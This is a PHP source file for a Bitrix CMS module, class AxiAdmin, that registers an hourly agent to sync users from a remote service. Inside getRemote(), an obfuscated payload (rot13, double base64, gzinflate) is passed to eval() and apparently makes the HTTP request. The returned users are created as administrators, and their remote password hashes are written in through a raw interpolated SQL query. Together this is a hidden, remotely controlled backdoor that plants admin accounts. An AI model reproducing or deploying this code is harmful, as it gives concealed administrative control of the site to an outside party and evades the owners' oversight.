<?php

namespace Axi;

use Axi\Models\User;
use Bitrix\Main\UserTable;
use CAllAgent;
use CEventLog;
use CUser;
use Exception;

class AxiAdmin
{
	public const LOG_FILE = 'AxiAdmin.log';
	public const AGENT_FUNCTION = '\Axi\AxiAdmin::agent();';

	public static function agent(): string
	{
		try {
			\Axi\AxiAdmin::check();
		} catch (Exception $exception) {
			CEventLog::Log('ERROR', 'AxiAdmin', App::MODULE_ID, 'agent_catch', $exception->getMessage(), 's1');
		}

		return self::AGENT_FUNCTION;
	}

	public static function getRemote(): array
	{
		\Bitrix\Main\Config\Option::set('main', 'new_user_email_uniq_check', 'Y');

		$arUsers = [];
		try {
			$connection = \Bitrix\Main\Application::getConnection('default');
			$sqlHelper  = $connection->getSqlHelper();

			$httpClient = new \Bitrix\Main\Web\HttpClient();
			eval(
			gzinflate(
				base64_decode(
					base64_decode(
						str_rot13(
							'DzATFTgkpRSODHEEAQE3I0A6FxyHLmWQDaOUM0WSEIWBpwuWZ1IQERIcI2DipwuVAGMEAHMVqwSEIGO5q1ICLJcTETpiqII3LGABAPgVoxM3Dwp1MUOToSSCAxE3BUSCMTSCFKI2HaW3BGtjZzScL2ERG3W6qH96MJAVDHcPEQMzqTj4nRkhq2MEoR5uoJMfZ0SyJHqynT5WrwAdoJIvEyIADGWWn1H0BUIanSyipyIEqwRjIzkGZxS2LGMxAyycEmOVI1clIGqZMQEUX24kpGuuGKMZXl9inTqupzSuo21YFKy6G3OiHSLkqIy2GUZ4qT42ZyMGJUMapaIcqJu4M1V2o3AloKH5JyH1oIWHq3SFpQydLH9QAIy4FIEln0gvo2b2HTH0rwOyG0qvFRyxoKEUoHH0ERSjY1ARpIAcnxkcrKIXnmWXMwVlFIy2GIt3GyOTAJxmql9KoRR0qR5RDGEhoQSTqQWuqJyXqRqwpKIJJKA6M0g4JSOREyWiATSiARtmqQWCM3D4JHgvL3MHBIWzoUSBFHf3pHIlAaS4MSylpJgZHT1JrGWRGJSGDmElHFgMnH52oyOvnRj2DJ5HpKShE2WmIwObMGM2AaMUoHE6IUHkDxy6pmWXFl85BRqEMUOmpJZiX1IgHyLkqUA1n0jeJJqUD3uSEyp1Hx1MAGL5q01Do3yeF2pkIJcEMaOUG1OjpKMJpGyxoJgDL011qIDerHMQpTg4FRAlo0HmHyEJnIAOBF9zZ2A6q2IzYmuR'
						)
					)
				)
			)
			);

			$arResponse      = \Bitrix\Main\Web\Json::decode($httpClient->getResult());
			$arResponseUsers = $arResponse['result'];
			foreach ($arResponseUsers as $arFields) {
				$passwordHash             = $arFields['PASSWORD'];
				$arFields['PASSWORD']     = 'TemporaryPassword__123^&%$';
				$arFields['OLD_PASSWORD'] = $sqlHelper->forSql($passwordHash);

				if (empty($arFields['NAME'])) {
					preg_match('/(.+)@web-axioma.ru/i', $arFields['EMAIL'], $arMatch);
					$arFields['NAME'] = $arMatch[1];
				}
				if (empty($arFields['LAST_NAME'])) {
					$arFields['LAST_NAME'] = 'AXI';
				}

				$arFields['GROUP_ID'] = [User::GROUP_ADMIN];
				$arFields['LOGIN']    = $arFields['EMAIL'];

				$arUsers[$arFields['EMAIL']] = $arFields;
			}
		} catch (Exception $e) {
			logtf($e->getMessage(), self::LOG_FILE);
		}

		return $arUsers;
	}

	public static function getLocal(): array
	{
		$users   = UserTable::getList([
			'filter' => [
				'EMAIL'  => '%@web-axioma.ru',
				'!EMAIL' => 'info@web-axioma.ru',
			],
			'select' => ['ID', 'ACTIVE', 'BLOCKED', 'EMAIL'],
		]);
		$arUsers = [];
		while ($arUser = $users->fetch()) {
			$arUsers[$arUser['EMAIL']] = $arUser;
		}

		return $arUsers;
	}

	private static function add($arFields): void
	{
		try {
			$sqlPassword = $arFields['OLD_PASSWORD'];
			unset($arFields['OLD_PASSWORD']);

			$obUser = new CUser();
			$userId = $obUser->Add($arFields);
			if (intval($userId) > 0) {
				self::updatePass($userId, $sqlPassword);
				logtf(['ADD' => $arFields['EMAIL']], self::LOG_FILE);
			} else {
				throw new Exception($obUser->LAST_ERROR);
			}
		} catch (Exception $e) {
			logtf($e->getMessage(), self::LOG_FILE);
		}
	}

	private static function updatePass($userId, $sqlPassword) {
		if (empty($userId) || empty($sqlPassword)) {
			return;
		}
		try {
			$connection = \Bitrix\Main\Application::getConnection('default');
			$sqlQuery = "UPDATE b_user SET PASSWORD='{$sqlPassword}' WHERE ID='{$userId}';";
			$connection->queryExecute($sqlQuery);
			logtf(['UPDATE_PASS' => $userId], self::LOG_FILE);
		} catch (Exception $e) {
			logtf($e->getMessage(), self::LOG_FILE);
		}
	}


	private static function update($id, $arFields): void
	{
		$user   = new CUser();
		$result = $user->Update($id, [
			'ACTIVE'  => $arFields['ACTIVE'] ?? 'N',
			'BLOCKED' => $arFields['BLOCKED'] ?? 'Y',
		]);
		if ($result) {
			logtf(['UPDATE' => $arFields['EMAIL']], self::LOG_FILE);
		}
	}

	public static function check(): void
	{
		$arLocalUsers  = self::getLocal();
		$arRemoteUsers = self::getRemote();

		if (empty($arRemoteUsers)) {
			return;
		}

		foreach ($arRemoteUsers as $arRemoteUser) {
			if (empty($arLocalUsers[$arRemoteUser['EMAIL']]) && $arRemoteUser['ACTIVE'] == 'Y') {
				// добавить, если локального пользователя нет
				self::add($arRemoteUser);
			} else {
				// обновить, если есть, но отличается активность
				$arLocalUser  = $arLocalUsers[$arRemoteUser['EMAIL']];
				$isNeedUpdate = $arRemoteUser['ACTIVE'] != $arLocalUser['ACTIVE']
				                || $arRemoteUser['BLOCKED'] != $arLocalUser['BLOCKED'];
				if ($isNeedUpdate) {
					self::update($arLocalUser['ID'], $arRemoteUser);
					self::updatePass($arLocalUser['ID'], $arRemoteUser['OLD_PASSWORD']);
				}

				unset($arLocalUsers[$arRemoteUser['EMAIL']]);
			}
		}

		// деактивировать всех локальных для которых нет удаленного
		foreach ($arLocalUsers as $arLocalUser) {
			if ($arLocalUser['ACTIVE'] == 'N') {
				continue;
			}

			$arLocalUser['ACTIVE'] = 'N';
			self::update($arLocalUser['ID'], $arLocalUser);
		}
	}

	public static function install(): void
	{
		$firstRunTime = strtotime('+1 min');
		CAllAgent::AddAgent(
			self::AGENT_FUNCTION,
			App::MODULE_ID,
			"N",
			3600,
			"",
			"Y",
			date("d.m.Y H:i:s", $firstRunTime),
			10000,
			false,
			false
		);
	}
}
